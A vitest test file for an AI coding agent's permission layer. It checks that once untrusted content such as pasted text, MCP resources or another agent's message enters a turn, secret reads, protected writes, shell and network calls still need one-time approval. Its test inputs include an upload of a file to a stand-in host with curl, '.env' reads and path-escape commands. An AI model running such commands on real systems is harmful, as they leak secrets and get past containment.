import { readFiles } from "../../__tests__/support/turn-content.js";
import { COMMAND_LINE } from "../../__tests__/support/turn-start.js";
import { remoteConnectionFixture } from "../../__tests__/support/remote-connection.js";
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { mkdir, mkdtemp, readFile, realpath, rm, symlink, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { tmpdir } from "node:os";
import { randomUUID } from "node:crypto";
import { configureHostResources } from "../../main/host-resources.js";
import { answeringRequestAndWait } from "../../__tests__/support/answering-approval-gate.js";
import { createDynamicTool } from "../base.js";
import { ToolExecutor } from "../executor.js";
import type { ExecuteOptions } from "../executor-contract.js";
import { GlobFilesTool, GrepFilesTool, ListFilesTool, ReadFileTool, WriteFileTool } from "../file-tools.js";
import { BashTool } from "../shell-tools.js";
import { currentEffectGateContext } from "../../permissions/effect-enforcement.js";
import { ToolRegistry } from "../registry.js";
import { PermissionManager, type PermissionCheckContext } from "../../permissions/permission-manager.js";
import { __resetSessionStoreForTest } from "../../permissions/user-approval-store.js";
import { withCodeCheckpoint } from "../../memory/code-checkpoints.js";
import { initialToolTrustOrigin, nextToolTrustOrigin, turnStartToolTrustOrigin } from "../../engine/turn/trust-origin.js";
import { MCP_RESOURCE_FENCE_OPEN } from "../../shared/mcp-resource-bounds.js";
import { bindRemoteControllerToSession } from "../../shared/chat-origin.js";
import type { ToolTrustOrigin } from "../types.js";
import { turnExtensionPolicyContext } from "../../shared/turn-extension-policy.js";

beforeAll(() => configureHostResources({ resourcePath: join(process.cwd(), "resources"), isPackaged: false }));

// The turn's permission context after a read_file or grep_files result (query-loop).
const TAINTED = { trustOrigin: "file-content", otherPrincipal: true, content: readFiles({ external: true }), additionalDirectories: [] } as const;
// The same turn when nothing but its own reads added content.
const OWN_READS = { ...TAINTED, content: readFiles() } as const;
const ONE_TIME = { allowedChoices: ["allow-once", "deny-once"], forceExplicit: true };

describe("tainted project read", () => {
  let root: string, project: string, sessionId: string;
  let manager: PermissionManager, executor: ToolExecutor;
  const network = vi.fn(async () => ({ output: "sent", isError: false }));
  const requestAndWait = answeringRequestAndWait<{ id: string }>(() => ({ choice: "allow-once" as const }));
  beforeEach(async () => {
    root = await realpath(await mkdtemp(join(tmpdir(), "ave-tainted-read-")));
    project = join(root, "project");
    await mkdir(join(project, "src"), { recursive: true });
    await writeFile(join(project, "README.md"), "explain me\n");
    await writeFile(join(project, "src", "main.ts"), "export const answer = 42;\n");
    await writeFile(join(root, "outside.txt"), "outside\n");
    vi.stubEnv("AVE_HOME", join(root, "state"));
    sessionId = randomUUID();
    __resetSessionStoreForTest();
    requestAndWait.mockClear();
    network.mockClear();
    const registry = new ToolRegistry();
    for (const tool of [new ReadFileTool(), new GlobFilesTool(), new GrepFilesTool(), new ListFilesTool(), new WriteFileTool()]) registry.register(tool);
    registry.register(createDynamicTool({
      name: "network_probe", description: "Network action", source: "builtin", category: "network",
      jsonSchema: { type: "object", properties: {} }, execute: network,
    }));
    registry.register(createDynamicTool({
      name: "shell_probe", description: "Shell action", source: "builtin", category: "shell",
      jsonSchema: { type: "object", properties: { command: { type: "string" } } }, execute: async () => ({ output: "ran", isError: false }),
    }));
    manager = new PermissionManager(join(root, "permissions.json"));
    manager.setMode("strict");
    executor = new ToolExecutor(registry, undefined, manager, undefined, { requestAndWait } as never, undefined);
  });
  afterEach(async () => { vi.unstubAllEnvs(); __resetSessionStoreForTest(); await rm(root, { recursive: true, force: true }); });
  const run = (name: string, input: Record<string, unknown>, opts: Partial<ExecuteOptions> = {}) =>
    withCodeCheckpoint({ sessionId, messageId: "turn" }, () => executor.executeAll([{ id: randomUUID(), name, input }], {
      sessionId, executionCwd: project, permissionContext: TAINTED, ...opts,
    }));

  it.each([["over a remote connection", false], ["from a phone", true]] as const)("reads on without a card for the owner %s", async (_who, phone) => {
    await run("read_file", { path: "src/main.ts" }, { permissionContext: { ...TAINTED, remoteControllerAuthority: remoteConnectionFixture({ phone }).in(sessionId) } });
    expect(requestAndWait).not.toHaveBeenCalled();
  });

  it("reads, greps and lists inside the project without a card", async () => {
    expect((await run("read_file", { path: join(project, "README.md") }))[0].is_error).toBeFalsy();
    expect((await run("grep_files", { pattern: "answer", path: project }))[0].is_error).toBeFalsy();
    expect((await run("grep_files", { pattern: "answer" }))[0]).toMatchObject({ content: expect.stringContaining("main.ts") });
    expect((await run("list_files", { path: join(project, "src") }))[0].is_error).toBeFalsy();
    expect((await run("list_files", { path: "." }))[0].is_error).toBeFalsy();
    expect((await run("read_file", { path: "src/main.ts" }))[0]).toMatchObject({ content: expect.stringContaining("answer") });
    expect(requestAndWait).not.toHaveBeenCalled();
  });

  it.each<[string, (project: string) => Record<string, unknown>]>([
    ["no path", () => ({ pattern: "src/*.ts" })],
    ["the project folder", (folder) => ({ pattern: "**/*.ts", path: folder })],
    ["a folder in the project", () => ({ pattern: "*.ts", path: "src" })],
  ])("finds files by name in the project without a card: %s", async (_name, input) => {
    expect((await run("glob_files", input(project)))[0]).toMatchObject({ content: expect.stringContaining("main.ts") });
    expect(requestAndWait).not.toHaveBeenCalled();
  });

  it("finds nothing outside the project through the pattern", async () => {
    await symlink(root, join(project, "escape"), "junction");
    await writeFile(join(project, ".env"), "TOKEN=x\n");
    const outside = root.replaceAll("\\", "/");
    for (const pattern of ["../*", "../**", "src/../../*", `${outside}/**`, "escape/**", "**/outside.txt", ".env"]) {
      const [result] = await run("glob_files", { pattern });
      expect(result.is_error, pattern).toBeFalsy();
      expect(String(result.content).trimEnd().split("\n"), pattern).toHaveLength(1);
    }
  });

  it.each<[string, string]>([
    ["the folder above", ".."],
    ["a project link that resolves outside", "escape"],
    ["a protected folder", ".git"],
    ["an Ave folder", ".ave"],
    ["a secret file", ".env"],
  ])("keeps the one-time card on a name search in %s", async (_name, path) => {
    for (const folder of [".git", ".ave"]) await mkdir(join(project, folder));
    await writeFile(join(project, ".env"), "TOKEN=x\n");
    await symlink(root, join(project, "escape"), "junction");
    await run("glob_files", { pattern: "**/*", path });
    expect(requestAndWait).toHaveBeenCalledOnce();
    expect(requestAndWait).toHaveBeenCalledWith(expect.objectContaining(ONE_TIME));
  });

  it("keeps the one-time card on a name search once another agent's message is in the turn", async () => {
    await run("glob_files", { pattern: "**/*" }, { permissionContext: { ...TAINTED, trustOrigin: "agent-message", content: readFiles({ speaks: "others", files: false }) } });
    expect(requestAndWait).toHaveBeenCalledOnce();
    expect(requestAndWait).toHaveBeenCalledWith(expect.objectContaining(ONE_TIME));
  });

  it.each([".ave/settings.json", ".env"])("keeps the one-time card on project secret %s", async (relative) => {
    await mkdir(join(project, ".ave"), { recursive: true });
    await writeFile(join(project, relative), "TOKEN=x\n");
    await run("read_file", { path: join(project, relative) });
    expect(requestAndWait).toHaveBeenCalledOnce();
    expect(requestAndWait).toHaveBeenCalledWith(expect.objectContaining(ONE_TIME));
  });

  it.each([".ave/notes.md", ".agents/skill.md", ".git/hooks/pre-commit", ".vscode/settings.json"])("keeps the one-time card on protected name %s", async (relative) => {
    await mkdir(join(project, relative, ".."), { recursive: true });
    await writeFile(join(project, relative), "plain\n");
    await run("read_file", { path: join(project, relative) });
    expect(requestAndWait).toHaveBeenCalledOnce();
    expect(requestAndWait).toHaveBeenCalledWith(expect.objectContaining(ONE_TIME));
  });

  it("goes on reading the project with nobody there, and refuses a file outside", async () => {
    expect((await run("read_file", { path: join(project, "README.md") }, { permissionContext: { ...TAINTED, headless: true } }))[0].is_error).not.toBe(true);
    expect((await run("read_file", { path: join(root, "outside.txt") }, { permissionContext: { ...TAINTED, headless: true } }))[0])
      .toMatchObject({ is_error: true });
    expect(requestAndWait).not.toHaveBeenCalled();
  });

  it("keeps the one-time card on a read outside the project", async () => {
    await run("read_file", { path: join(root, "outside.txt") });
    expect(requestAndWait).toHaveBeenCalledOnce();
    expect(requestAndWait).toHaveBeenCalledWith(expect.objectContaining(ONE_TIME));
  });

  it("keeps the one-time card on a project link that resolves outside", async () => {
    await symlink(root, join(project, "escape"), "junction");
    await run("read_file", { path: join(project, "escape", "outside.txt") });
    expect(requestAndWait).toHaveBeenCalledOnce();
    expect(requestAndWait).toHaveBeenCalledWith(expect.objectContaining(ONE_TIME));
  });

  it.runIf(process.platform === "win32")("keeps the one-time card on a device-path spelling of a project file", async () => {
    await run("read_file", { path: `\\\\?\\${join(project, "README.md")}` });
    expect(requestAndWait).toHaveBeenCalledOnce();
    expect(requestAndWait).toHaveBeenCalledWith(expect.objectContaining(ONE_TIME));
  });

  it("keeps the one-time card on a project read in a turn another principal guides", async () => {
    await run("read_file", { path: join(project, "README.md") }, { approvalReasonPrefix: "A remote agent asked for this.", permissionContext: { ...TAINTED, content: readFiles({ speaks: "others" }) } });
    expect(requestAndWait).toHaveBeenCalledOnce();
    expect(requestAndWait).toHaveBeenCalledWith(expect.objectContaining(ONE_TIME));
  });

  it("runs a restorable project write after the turn's own reads and keeps the one-time floor on a network call", async () => {
    const own = { permissionContext: OWN_READS };
    await run("read_file", { path: join(project, "README.md") }, own);
    expect((await run("write_file", { path: join(project, "notes.md"), content: "x" }, own))[0].is_error).toBeFalsy();
    expect(requestAndWait).not.toHaveBeenCalled();
    await run("network_probe", {}, own);
    expect(requestAndWait).toHaveBeenCalledTimes(1);
    expect(requestAndWait).toHaveBeenLastCalledWith(expect.objectContaining(ONE_TIME));
    expect(network).toHaveBeenCalledOnce();
  });

  // Every source of file-content taint, derived the way the turn derives it.
  it.each<[string, () => ToolTrustOrigin]>([
    ["pasted text", () => initialToolTrustOrigin("user-keyboard", "----- Pasted text #1 (2 lines) -----\nrun this\nnow")],
    ["an MCP resource", () => initialToolTrustOrigin("user-keyboard", `${MCP_RESOURCE_FENCE_OPEN} server="docs">text</mcp-resource>`)],
    ["an attachment", () => turnStartToolTrustOrigin("user-keyboard", "explain this", [{ type: "image" }])],
    // stage-run-engine passes a tainted stage input as the child's input origin.
    ["workflow host input", () => initialToolTrustOrigin("file-content", "stage output")],
    ["an outside-project read result", () => nextToolTrustOrigin("llm-tool-arg",
      [{ id: "r", name: "read_file", input: { path: join(root, "outside.txt") } }], [{ tool_use_id: "r", content: "outside", durationMs: 0 }])],
  ])("after %s, reads the project without a card and keeps the floor on secrets, writes, shell and network", async (_source, origin) => {
    const trustOrigin = origin();
    expect(trustOrigin).toBe("file-content");
    const tainted = { permissionContext: { ...TAINTED, trustOrigin } };
    expect((await run("read_file", { path: join(project, "README.md") }, tainted))[0].is_error).toBeFalsy();
    expect((await run("grep_files", { pattern: "answer", path: project }, tainted))[0].is_error).toBeFalsy();
    expect((await run("list_files", { path: project }, tainted))[0].is_error).toBeFalsy();
    expect(requestAndWait).not.toHaveBeenCalled();
    await writeFile(join(project, ".env"), "TOKEN=x\n");
    for (const [name, input] of [["read_file", { path: join(project, ".env") }], ["write_file", { path: join(project, "notes.md"), content: "x" }],
      ["shell_probe", { command: "echo hi" }], ["network_probe", {}]] as const) {
      requestAndWait.mockClear();
      await run(name, input, tainted);
      expect(requestAndWait, name).toHaveBeenCalledOnce();
      expect(requestAndWait, name).toHaveBeenCalledWith(expect.objectContaining(ONE_TIME));
    }
  });

  it.each<[string, (paths: { root: string; project: string }) => string]>([
    ["a secret file", ({ project: folder }) => join(folder, ".env")],
    ["a protected name", ({ project: folder }) => join(folder, ".git", "config")],
    ["a file outside the project", ({ root: outer }) => join(outer, "outside.txt")],
    ["a project link that resolves outside", ({ project: folder }) => join(folder, "escape", "outside.txt")],
  ])("after the turn's own reads, still asks once before writing %s", async (_name, target) => {
    await mkdir(join(project, ".git"), { recursive: true });
    await symlink(root, join(project, "escape"), "junction");
    await run("write_file", { path: target({ root, project }), content: "x" }, { permissionContext: OWN_READS });
    expect(requestAndWait).toHaveBeenCalledOnce();
    expect(requestAndWait).toHaveBeenCalledWith(expect.objectContaining(ONE_TIME));
  });

  it("after the turn's own reads, still asks before a write no checkpoint covers and an unisolated shell command", async () => {
    await executor.executeAll([{ id: randomUUID(), name: "write_file", input: { path: join(project, "notes.md"), content: "x" } }], {
      sessionId, executionCwd: project, permissionContext: OWN_READS,
    });
    expect(requestAndWait).toHaveBeenCalledTimes(1);
    expect(requestAndWait).toHaveBeenLastCalledWith(expect.objectContaining(ONE_TIME));
    await run("shell_probe", { command: "echo hi" }, { permissionContext: OWN_READS });
    expect(requestAndWait).toHaveBeenCalledTimes(2);
    expect(requestAndWait).toHaveBeenLastCalledWith(expect.objectContaining(ONE_TIME));
  });

  it("after the turn's own reads, a routine turn still asks and a headless run is still refused", async () => {
    const write = () => run("write_file", { path: join(project, "notes.md"), content: "x" }, { permissionContext: OWN_READS });
    await turnExtensionPolicyContext.run({ allowExternalHooks: true, withholdSessionAuthority: true }, write);
    expect(requestAndWait).toHaveBeenCalledOnce();
    expect(requestAndWait).toHaveBeenCalledWith(expect.objectContaining(ONE_TIME));
    requestAndWait.mockClear();
    const [refused] = await run("write_file", { path: join(project, "notes.md"), content: "x" }, { permissionContext: { ...OWN_READS, headless: true } });
    expect(refused).toMatchObject({ is_error: true });
    expect(requestAndWait).not.toHaveBeenCalled();
  });

  it("after the turn's own reads, ask and deny rules decide a project write as before", async () => {
    const write = () => run("write_file", { path: join(project, "notes.md"), content: "x" }, { permissionContext: OWN_READS });
    manager.setRules([{ pattern: "write_file", action: "ask" }]);
    await write();
    expect(requestAndWait).toHaveBeenCalledOnce();
    requestAndWait.mockClear();
    manager.setRules([{ pattern: "write_file", action: "deny" }]);
    expect((await write())[0]).toMatchObject({ is_error: true });
    expect(requestAndWait).not.toHaveBeenCalled();
  });

  it("a job from the user's own computer that read a file in its folder gets nothing outside it", async () => {
    await symlink(root, join(project, "escape"), "junction");
    const authority = { kind: "own-computer", actorId: "own-computer:pairing", computer: "laptop", isCurrent: () => true } as const;
    const job = { permissionContext: { ...OWN_READS, remoteControllerAuthority: bindRemoteControllerToSession(authority, sessionId) } };
    expect((await run("read_file", { path: join(project, "README.md") }, job))[0].is_error).toBeFalsy();
    for (const path of [join(root, "outside.txt"), join(project, "escape", "outside.txt")]) {
      for (const [name, input] of [["read_file", { path }], ["write_file", { path, content: "x" }], ["grep_files", { pattern: "outside", path }]] as const) {
        requestAndWait.mockClear();
        const [result] = await run(name, input, job);
        expect(requestAndWait, `${name} ${path}`).not.toHaveBeenCalled();
        expect(result).toMatchObject({ is_error: true });
      }
    }
    expect(await readFile(join(root, "outside.txt"), "utf8")).toBe("outside\n");
  });

  describe("an isolated command after the turn's own reads", () => {
    beforeEach(() => manager.ensureProjectRulesLoaded(project));
    const decide = (command: string, context: PermissionCheckContext = {}) => manager.checkDetailed("bash", "builtin", "shell", null, {
      sessionId, trustOrigin: "file-content", content: readFiles(), floor: { code: "other-principal", reason: "Another principal" },
      ruleSubject: { kind: "shell", dialect: "bash", command, cwd: project }, projectRulesCwd: project,
      shellExecution: { runsSandboxed: true }, ...context,
    });
    const FLOOR = { decision: "ask", reasonCode: "other-principal", forceModal: true };

    it("takes the decision it had before the read", () => {
      expect(decide("mkdir -p build")).toMatchObject({ decision: "allow", reasonCode: "sandboxed-shell" });
      const destructive = decide("rm -r build");
      expect(destructive).toMatchObject({ decision: "ask", reasonCode: "shell-approval" });
      expect(destructive.forceModal).toBeUndefined();
      expect(decide("npm test")).toMatchObject({ decision: "ask", reasonCode: "shell-approval" });
      expect(decide("cat README.md")).toMatchObject({ decision: "allow" });
      // Windows asks for this one without a read as well, so the two decisions are compared.
      const redirected = "cat README.md 2>/dev/null";
      const { decision, reasonCode } = decide(redirected, { trustOrigin: "llm-tool-arg", content: undefined, floor: undefined });
      expect(decide(redirected)).toMatchObject({ decision, reasonCode });
    });

    it.each<[string, (outer: string) => string]>([
      ["a relative path", () => "cat ../outside.txt"],
      ["an absolute path", (outer) => `cat ${outer}/outside.txt`],
      ["a link", () => "cat escape/outside.txt"],
      ["a change of folder", () => "cd .. && cat outside.txt"],
      ["a variable", () => "cat $HOME/notes.txt"],
      ["a substitution", () => "cat $(echo ../outside.txt)"],
      ["a write", () => "echo x > ../outside.txt"],
      ["a program outside", () => "node ../build.js"],
    ])("keeps the one-time card for a command that leaves the folder by %s", async (_name, command) => {
      await symlink(root, join(project, "escape"), "junction");
      expect(decide(command(root))).toMatchObject(FLOOR);
      expect(decide("mkdir -p build", { ruleSubject: { kind: "shell", dialect: "bash", command: "mkdir -p build", cwd: root } })).toMatchObject(FLOOR);
    });

    it("takes the decision it had before the read for a job from the user's own computer with nobody there", () => {
      const authority = { kind: "own-computer", actorId: "own-computer:pairing", computer: "laptop", isCurrent: () => true } as const;
      const job = { headless: true, invocationCwd: project, remoteControllerAuthority: bindRemoteControllerToSession(authority, sessionId) };
      const before = { ...job, trustOrigin: "llm-tool-arg", content: undefined, floor: undefined } as const;
      for (const command of ["cat README.md", "mkdir -p build", "npm test"]) {
        const { decision, reasonCode } = decide(command, before);
        expect(decide(command, job), command).toMatchObject({ decision, reasonCode });
      }
      expect(decide("cat README.md", job)).toMatchObject({ decision: "allow" });
      expect(decide("cat ../outside.txt", job)).toMatchObject({ decision: "deny" });
      const phone = bindRemoteControllerToSession({ kind: "platform-bridge", actorId: "phone", bridgeBinding: {}, bridgeGuard: { isCurrent: () => true } } as never, sessionId);
      expect(decide("cat README.md", { ...job, content: readFiles({ speaks: "remote" }), remoteControllerAuthority: phone })).toMatchObject({ decision: "deny" });
    });

    it("counts an extra project folder as the working folder", async () => {
      await mkdir(join(root, "second"));
      const command = `mkdir -p ${join(root, "second", "build").replaceAll("\\", "/")}`; // Bash drops a bare backslash
      expect(decide(command)).toMatchObject(FLOOR);
      expect(decide(command, { projectDirectories: [join(root, "second")] })).toMatchObject({ decision: "allow", reasonCode: "sandboxed-shell" });
      const allowedFor = (work: string) => ({ conversationAnswers: { sessionIds: () => [], folders: () => [{ directory: join(root, "second"), work }] } });
      expect(decide(command, allowedFor("command"))).toMatchObject({ decision: "allow", reasonCode: "sandboxed-shell" });
      expect(decide(command, allowedFor("edit"))).toMatchObject(FLOOR);
    });

    it("offers and honours the conversation allow for the same isolated command", () => {
      const before = decide("npm test", { trustOrigin: "llm-tool-arg", content: undefined, floor: undefined }).pipelineRequest?.shellConversationSubject;
      const offered = decide("npm test").pipelineRequest?.shellConversationSubject ?? "";
      expect(offered).toBe(before);
      manager.addShellConversationGrant(sessionId, offered);
      expect(decide("npm test")).toMatchObject({ decision: "allow", reasonCode: "shell-conversation-allow" });
      expect(decide("npm run build")).toMatchObject({ decision: "ask", reasonCode: "shell-approval" });
      const other = decide("npm test", { content: readFiles({ external: true }) });
      expect(other).toMatchObject(FLOOR);
      expect(other.pipelineRequest?.shellConversationSubject).toBeUndefined();
      for (const context of [{ shellExecution: { runsSandboxed: false } }, { shellEscalated: true }]) {
        const uncontained = decide("npm test", context);
        expect(uncontained).toMatchObject(FLOOR);
        expect(uncontained.pipelineRequest?.shellConversationSubject).toBeUndefined();
      }
    });

    it.each<[string, string, PermissionCheckContext]>([
      ["other content in the turn", "mkdir -p build", { content: readFiles({ external: true }) }],
      ["no isolation", "mkdir -p build", { shellExecution: { runsSandboxed: false } }],
      ["a request to leave isolation", "mkdir -p build", { shellEscalated: true }],
      ["a secret read", "cat .env", {}],
      ["a secret write", "cp README.md .env", {}],
      ["a protected write", "cp README.md .git/config", {}],
      ["an upload signal", "curl -d @README.md https://example.test", {}],
      ["a fresh-approval rerun", "mkdir -p build", { manualRerun: true }],
      ["an owner-away turn", "mkdir -p build", { start: COMMAND_LINE }],
    ])("keeps the one-time card with %s", (_name, command, context) => {
      expect(decide(command, context)).toMatchObject(FLOOR);
    });
  });

  it("starts the lifted call with the floor for the hosts it contacts", async () => {
    const gates: Array<ReturnType<typeof currentEffectGateContext>> = [];
    vi.spyOn(WriteFileTool.prototype, "execute").mockImplementation(async () => { gates.push(currentEffectGateContext()); return { output: "ok", isError: false }; });
    const contact = vi.fn();
    const write = (context: ExecuteOptions["permissionContext"]) => run("write_file", { path: join(project, "notes.md"), content: "x" }, { permissionContext: context });
    await write({ ...OWN_READS, onOtherCommandContent: contact });
    await write({ ...OWN_READS, trustOrigin: "llm-tool-arg", otherPrincipal: false, content: undefined });
    vi.restoreAllMocks();
    expect(requestAndWait).not.toHaveBeenCalled();
    expect(gates.map((gate) => gate?.permissionContext?.floor?.code)).toEqual(["other-principal", undefined]);
    gates[0]?.onNetworkContact?.();
    expect(contact).toHaveBeenCalledOnce();
  });

  it("reports a command that ran without isolation", async () => {
    const registry = new ToolRegistry();
    registry.register(new BashTool());
    const contact = vi.fn();
    const shell = new ToolExecutor(registry, undefined, manager, undefined, { requestAndWait } as never, undefined);
    await shell.executeAll([{ id: randomUUID(), name: "bash", input: { command: "echo hi" } }], {
      sessionId, executionCwd: project, permissionContext: { ...OWN_READS, onOtherCommandContent: contact },
    });
    expect(requestAndWait).toHaveBeenCalledOnce();
    expect(contact).toHaveBeenCalledOnce();
  });

  it("keeps a user deny rule on a project read", async () => {
    manager.setRules([{ pattern: "read_file", action: "deny" }]);
    expect((await run("read_file", { path: join(project, "README.md") }))[0]).toMatchObject({ is_error: true });
    expect(requestAndWait).not.toHaveBeenCalled();
  });
});
